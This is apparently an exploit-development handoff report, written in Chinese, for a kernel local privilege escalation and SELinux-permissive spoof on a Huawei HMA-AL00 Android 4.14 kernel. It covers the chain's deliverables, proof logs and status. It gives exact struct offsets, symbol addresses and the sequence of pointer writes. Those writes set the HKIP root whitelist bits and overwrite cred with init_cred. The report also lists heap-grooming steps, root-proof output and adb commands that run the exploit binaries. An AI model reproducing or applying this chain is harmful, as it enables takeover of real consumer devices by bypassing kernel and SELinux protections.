# 交付说明：已交付什么、缺什么、证据在哪

> **★ 交付状态（2026-12-29，最新）：A2（伪装 SELinux permissive）真机首次成功**，并同时完成
> sink-lock 修复的首次真机复验（**部分**：11 次写全完成、park 后 >29 分钟无自发 panic，但该 boot
> 内核从未 suspend ⇒ freezer 触发路径未重放；合并运行；设备二进制
> `work/diag/shizuku/build/ghostlock-dev-routeA-perm`
> sha `9430baa9021af644da2dbc27ae724f0e033c93709719dbcfc0c447e661002aa2`）。
> A2 = S 页伪造 `ebitmap_node`（`startbit=1098`、`maps[1]=~0`）+ 2 笔 `gl_write`（pair 7/8）使
> `policydb.permissive_map` 指向它 ⇒ 源 type 命中窗口（确定性 1162..1225，另加 `maps[0]` 带来的
> 1137..1161 与随 slide 变化的低位集合）的 AVC 判定放行，`getenforce` 仍 Enforcing、域仍
> `u:r:shell:s0`。真机证据：`ls -ld /data/system/dropbox` rc=0 且审计 `… permissive=1`。
> 天花板：DAC 仍生效、`CAP_*`/mount/ptrace 需 A3、无内核模块/持久化；窗口内禁止读
> `/sys/fs/selinux/policy`；收尾只能重启。手册 `handoff/RUNBOOK-SHIZUKU-ROUTE-A-PERM.md`、
> 实现说明 `work/diag/shizuku/PLAN-A2-PERMISSIVE.md`、证据 `notes/EVIDENCE.md` §九·三十九。
> （2026-12-27 状态：Route A 成功后 ~15 分钟 panic 已定位并修复，见 §九·三十七；
> 该修复已于 2026-12-29 真机复验（部分，见 §九·三十九；freezer 触发路径未重放）。
> 收尾重启如期 panic（B 的 `task->pid=0` ⇒ `kernel/exit.c:785`，与 A2 无关，设备自动重启恢复）。
> 以下 2026-12-19 段落保留为 R9 交付记录。）
>
> **R9 交付（2026-12-19，真机全链成功一次）。** R8（waiter-stack 覆盖修复 +
> core_ctl exact-singleton CPU 选择）在 HMA-AL00 真机（USB，fresh boot）上完整跑通
> uid 2000 → uid 0：`r6-post guard=ok` → `WRITE-LANDED` → `slide=0x147fa00000
> 2MB_aligned=1` → `HKIP-PID0-VERIFY PASS` → `write2/3 rc=0/0` →
> **`B_PROOF_MARKER stage=1 uid=0 euid=0`**、子进程 `Uid: 0 0`、
> `CapEff=0000007fffffffff`，无 panic。设备二进制
> `exploit/build/ghostlock-dev-unix-null` sha256 `b88910f0…`；证据
> `notes/EVIDENCE.md` §九·三十五、`work/logs/dev-v8-full-r8.{raw,log}`；
> 预检 `work/tmp/r8-precheck-final.out` RESULT=PASS；RUNBOOK `handoff/RUNBOOK-R8.md`。
> **这是一次成功，不是统计结论**：残余 R8-R1..R8-R8（`work/diag/DEVICE-FIX-PLAN-R8.md`
> §3/§8.4）仍按概率性记录。
>
> **历史警告（2026-12-14，已被取代）**：当时认为"S2/HKIP 无可行后端、设备链不可行"，
> 因为 pipe bufs 不走 kmalloc-16k slab（本内核 `KMALLOC_MAX_CACHE_SIZE = 8192`，
> 16 KiB 走 `kmalloc_large`，order-2/3/4 页分配），且设备上无法把 pipe 调到 4 MiB。
> 之后改用 S2-free 的 `task+0x5F8` 清零（§九·三十一补 QEMU 10/10），再经 R2–R8
> 真机迭代（捕获/guard/order-3 groom/waiter-stack 覆盖修复），12-19 真机成功。
>
> 状态时间：本节 2026-12-19 更新；第一至六节为 2026-12-12/13 的 QEMU 靶场与真机
> 早期记录，历史价值保留。源码根 `build/Code_Opensource/kernel/`（见 `../README.md` §一）。

---

## 〇、交付总览（2026-12-19）

| 交付物 | 位置 / 证据 |
|---|---|
| 真机提权二进制（R8） | `exploit/build/ghostlock-dev-unix-null`（sha `b88910f0b38ea17271c29dc804e7286d2dbe4403fb80be976f0b26be539cc938`） |
| 真机预检脚本 | `scripts/r6-device-precheck.py`（`EXPECTED_GL_SHA` 已锁到 R8 二进制）；`scripts/check-device-waiter-geometry.py`（静态几何 PASS） |
| 真机执行手册 | `handoff/RUNBOOK-R8.md`（含 §5 执行结果记录） |
| QEMU 靶场二进制 | `exploit/build/ghostlock-scap-null`（v14 配方）、`ghostlock-scap-null-d200`、`ghostlock-scap-null-hkipneg` / `-neg`（负向） |
| 证据 | `notes/EVIDENCE.md`（§九·三十五）；`work/diag/R8-GATE-SUMMARY.md`；`work/logs/dev-v8-full-r8.{raw,log,devicefile}` |
| 偏移回归 | `scripts/verify-offsets.py` 121/121（重建内核）；设备偏移 `Image-hma` 反汇编定值 `REFERENCE-TABLE.md §6.0` |
| 防御性产出 | `notes/SECURITY-IMPACT.md` |

---

## 一、已交付：QEMU 上的完整无特权提权（无 `shrink`、无 fake fops、无间接调用）

**证据日志：`work/logs/gl-cred-r35..r40.log` —— 调整放空顺序后连续 6 次一次成功
（6/6，无一次 miss、无一次 hang）。**

```
[leak] S=… slot=… ; tight spray xattr=256
[gl] write1 (read mm->owner) rc=0
[gl] hkip bit:     bits=0xffffff907980c000 pid=207 write@0xffffff907980c014 rc=0
[gl] hkip gid bit: bits=0xffffff907980b000 rc=0
[gl] write2/3 rc=0/0
MARK_UID0 uid=0 euid=0 pid=207
[proof] open /tmp/proof-uid0.txt -> 3 errno=0
[proof] wrote path#0 (uid=0)
[gl] PROOF: MARK_UID0 uid=0 euid=0 pid=207
[gl] child status: Uid:	0	0	4294967254	0
```

链条（每一步都只用 `rb_erase` 的指针写）：

| # | 写什么 | 值 | 为什么 |
|---|---|---|---|
| 1 | `&random_table[5].data` | `mm_live + 0x318` | `proc_do_uuid()` 会把该指针处的 16 字节格式化成 `boot_id`，于是读回 `mm->owner`（活子进程的 `task_struct`） |
| 2 | `hkip_uid_root_bits + pid/8 - 5` | 一个内核指针 | 该数组是页对齐 `.bss`；`hkip_get_bit()` 就是 `bits[pos/8]>>(pos%8)`；内核指针第 5 字节恒 `0xff`，所以放在目标位下方 5 字节必然置上本 pid 的位 |
| 3 | `hkip_gid_root_bits + pid/8 - 5` | 同上 | `hkip_check_xid_root()` 先查 UID 再查 GID |
| 4 | `task + 0x8a0`（`real_cred`） | `init_cred` | |
| 5 | `task + 0x8a8`（`cred`） | `init_cred` | |

**为什么需要第 2、3 笔**：`hkip_check_uid_root()` 在 uid 为 0 时
`force_sig(SIGKILL)`（`drivers/hisi/hhee/hkip/critdata.c:57-77`），GID 同理；
而它的第一句 `hkip_get_current_bit(bits, true)` 就是"本任务是否被允许是 root"的
白名单位。实测 `gl-cred-r30`（不置位）与 `gl-cred-r33`（只置 UID 位）都被杀。

**groom（`gl-cred-r*` 全程无 `shrink`）**：目标 slab 由我们自己的对象在
groom CPU 上冻结 → 预填 13 次 push → 1 次 push 触发 `unfreeze_partials()` →
目标页进节点 partial 链 → 收掉 `pre`/`boundary`/`post` 让它变空 →
`discard_slab()` 释放 32 KiB → 用 32700 字节的 xattr（`kmalloc_large` →
`alloc_pages(order=3)`）把它抢回来，内容即假锁/假 waiter。

**要求 (c)**：全链只写数据指针，没有 `file_operations`、没有间接调用，
因此与 `CONFIG_CFI_CLANG` 无关。

---

## 二、偏移来源

| 项 | 值 | 来源 |
|---|---|---|
| `task->real_cred` / `cred` | `0x8a0` / `0x8a8` | `pahole build/kout-arm64/vmlinux`（本机构建，结构布局由头文件与配置决定，与 LTO/CFI 无关） |
| `mm->owner` | `0x318` | 同上 |
| `mm_struct` 步长 / 每 slab 对象 | 896 / 36 | 源码推算 + 真机 `/sys/kernel/slab/mm_struct -> :A-0000896` 印证 |
| `cpu_partial` / `min_partial` | 13 / 5 | `mm/slub.c:3771-3801`、`:3762-3768`、`:3982` |
| 载体深度 | `stack+0x3870`、waiter `stack+0x3bf0` | guest 内实测（`geo3-r1.txt`、`geo4-r1.txt`） |
| 静态符号 | `random_table`、`empty_zero_page`、`init_cred`、`hkip_*_root_bits` | QEMU 的 `/proc/kallsyms` |

---

## 三、真机上已完成的只读实测

| 项 | 结果 |
|---|---|
| 设备 | `192.168.1.4:5555`，`uid=2000(shell)`、`SELinux Enforcing`、`CapEff=0`、`CapBnd=0xc0` |
| 内核 | `4.14.116 #1 SMP PREEMPT Wed Jan 24 2024`，Android clang 9.0.3 (r353983c) |
| `CONFIG_CFI` | 有（`/proc/config.gz`，命中 5 处） |
| 载体 | **`ioctl(/dev/hwlog_exception, 0xad01, 1288B)` 返回 0**（SELinux 按 `ioctlcmd` 逐条放行） |
| `mm_struct` 别名 | `/sys/kernel/slab/mm_struct -> :A-0000896` |
| `/dev/hwlog_exception` | `crw-rw--w- root:log`，shell 在 `log` 组：可写、读路径也允许（`r_all`），但设备空闲时无条目 |

---

## 四、真机上已完成（逐条可对日志）

| 结论 | 证据文件 | 关键行 |
|---|---|---|
| 固件与设备同源 | `work/ota/NOTES.md` | 设备 `ro.build.description` = `HMA-AL00-user 104.0.0 HUAWEIHMA-AL00 121-CHN-LGRP1`；包内 `VERSION.mbn` = `HMA-LGRP1-CHN 104.0.0.121`；内核 banner 与 `/proc/version` 逐字节相同 |
| 205184 个符号 | `work/ota/Image-hma.kallsyms` | `_text` `0xffffff8008080000`、`init_cred` `0xffffff800b3d4060`、`random_table` `0xffffff800b662220`、`hkip_uid_root_bits` `0xffffff800ba71000`、`hkip_gid_root_bits` `0xffffff800ba72000`、`empty_zero_page` `0xffffff800b873000` |
| 载体可用 | 早期实测 | `ioctl(/dev/hwlog_exception, 0xad01, 1288B)` → 0 |
| 侧信道能拿 mm（不稳定） | `work/logs/dev-groom-r*.log`、`dev-full-r1.log`、`dev-probe-r1.log` | 共 17 条 `MM_LEAKED`；健康时 pile 41x，噪时 3~4x 直接 abort |
| setxattr 在真机不可用 | `dev-groom-r9/r10` | `tight spray: xattr=0` |
| order-3 spray 可用（AF_UNIX） | `dev-groom-r10`、`dev-full-r1` | `tight spray: af_unix=512 (order-3 datagrams)` |
| 链接时地址直接使用 → 内核 panic | `dev-full-r1.log` + 设备 uptime 归零 | 写阶段停在 `W WAIT_REQUEUE_PI` 之后，设备重启 |

## 五、真机还差什么（2026-12-13；**已由 12-14 ~ 12-19 进展解决**，历史）

真机侧已跑通：同源内核与 205184 个符号、侧信道拿 `mm`（多次）、无特权 groom
（burn 720 / pad / prefill 13 / 冻结 / 1 次 push / 按 fork 顺序精确放空）、
order-3 分配（32448 字节 AF_UNIX 报文，最多 4096 条）。

**同一份源码与编译参数在 QEMU 上 4/7 命中**（`gl-unixprobeq-r24/r26/r27/r29` 成功，`r25`/`r28`/`r30` 失败；成功时 `af_unix=4096` → `WRITE-LANDED`），
真机上 4 次全部在走链时 panic 重启。

两步都缺"可观测量"：

1. **回收是否命中无法判断**：真机没有 `/proc/slabinfo`、`/sys/kernel/slab/*`、
   `/proc/buddyinfo`；`/proc/zoneinfo` 只有全局 `nr_slab_unreclaimable`，
   噪声远大于一次 32 KiB 丢弃。
2. **slide 未知**：`CONFIG_RANDOMIZE_BASE=y`；链接时地址直接写会 panic；
   `/proc/kallsyms`、`kptr_restrict`、`/proc/cmdline`、`/proc/device-tree`、
   `/sys/fs/pstore` 全部不可读。

解除条件（任一即可）：一个 uid 2000 可读的 slab/页分配状态接口；或一个 uid 2000
可读的内核指针（后者同时给出 slide）。在此之前真机写实验只有 1/3~1/2 成功率，
且失败必然是重启。

## 六、复现

```bash
bash scripts/check-docs.sh

# QEMU 全链：4 次成功（r35/r36/r37/r38），每次约 20~25 分钟
TIMEOUT=1200 bash scripts/run-exploit.sh exploit/build/ghostlock-cred gl-cred-rN 1200 \
     0xffffffc000000000,0xffffffc080000000
grep -a "PROOF:" work/logs/gl-cred-rN.log

# 设备：groom（无指针写，不会重启）
adb push exploit/build/ghostlock-groomonly /data/local/tmp/gl-groomonly
adb push work/ota/syms-hma.txt /data/local/tmp/syms.txt
adb shell 'cd /data/local/tmp && ./gl-groomonly 0xffffffc000000000 0xffffffc080000000'
```

## 七、这轮修掉的实现 bug（都有日志对应）

- `held_count==0` 时 `kill_processes(held, held_count-1)` 传入 `SIZE_MAX` →
  SIGSEGV（`dev-probe-r1.log` 里 `KernelSnitch failed` 之后紧跟 `Segmentation fault`）；
- `mount("tmpfs")` 被拒后整条 xattr 路径失效 → 改为回退到已有目录，并在
  `xattr=0` 时改发 AF_UNIX 大报文；
- 放空+spray 的代码段被 `if (dw && dw_base >= 0)` 挡住（`dw` 来自 slab 计数，
  真机没有）→ `GL_FIXED_GEOM` 下无条件执行；
- 侧信道"变快"判据用绝对阈值（手机底噪 ~1µs，781ns 永远不满足）→ 改为
  "相对下降 ≥4 倍"；
- `clock_gettime` 偶发返回 0 使空桶基线为 0 → 多次采样直到非零。

---

## 八、结论（2026-12-13，目标收尾；**已被 2026-12-19 真机成功更新**，见 §〇）

### 交付了什么

1. **一个在 QEMU 上稳定可用的无特权提权实现**：`exploit/build/ghostlock-cred`，
   六次独立运行全部产出 `PROOF: MARK_UID0 uid=0` 与 `/tmp/proof-uid0.txt`。
   全链只用数据指针写：不依赖 `/sys/kernel/slab/*/shrink`、不依赖
   `kptr_restrict=0`、不使用 fake `file_operations`、没有一次间接调用。
2. **与真机同源的内核与符号表**：`work/ota/Image-hma`、`Image-hma.kallsyms`
   （205184 个符号），banner 与设备 `/proc/version` 逐字节相同。
3. **真机侧的全部前置能力**：载体 `0xad01`、侧信道拿 `mm`（日志 29 次）、
   无特权 groom 全流程、32448 字节 AF_UNIX 报文 order-3 分配（最多 4096 条）。
4. **一套"真机配置"下的验证**：`GL_FIXED_GEOM`（不读 slabinfo/sysfs）+
   `GL_NO_KALLSYMS` + AF_UNIX 报文 + 零符号写，在 QEMU 上 **4/7 命中**
   （`gl-unixprobeq-r24/r26/r27/r29`）。
5. **完整证据链**：每条结论都能对到 `work/logs/` 下的具体文件与行。

### 没交付什么（截至 2026-12-13）

**真机上的 uid 0 与 proof 文件。** 真机四次尝试（`dev-devprobe-r1..r5`）全部在
走链时 panic 重启。（**2026-12-19 更新**：此项已交付——R8 真机全链成功，见 §〇。）

### 为什么，以及再往下需要什么

1. **回收不可观测**：`/proc/slabinfo`、`/sys/kernel/slab/*`、`/proc/buddyinfo`
   全被拒；`/proc/zoneinfo` 只有全局 `nr_slab_unreclaimable`（约 4.4 万页），
   一次 32 KiB 丢弃只改变 8 页，淹没在噪声里。而 `i-answer.md` 的答 8 已经证明
   **源码里不存在"必然丢弃已知页"的路径**，所以命中率只能靠压缩摘链窗口
   （答 2 指出的 `acquire_slab():2022` 窗口）来提高，不能做到确定。
2. **slide 无来源**：`CONFIG_RANDOMIZE_BASE=y` 已确认编进内核；链接时地址直接写
   数据段会 panic（`dev-full-r1`）；`/proc/kallsyms`、`kptr_restrict`、
   `/proc/cmdline`、`/proc/device-tree`、`/sys/fs/pstore` 全部不可读。

**解除条件（任一）**：

- 一个 uid 2000 可读的内核指针（任意 `/proc`、`/sys` 或驱动 `ioctl` 返回结构）
  —— 同时给出 slide，之后按 `notes/DELIVERY.md` 第六节复现即可；
- 或一个 uid 2000 可读的 slab/页分配状态接口 —— 把 4/7 推到接近 1，
  但**仍然解决不了 slide**。

在没有其一之前，继续在真机上尝试只会以约 43% 的概率重启且看不到失败原因。
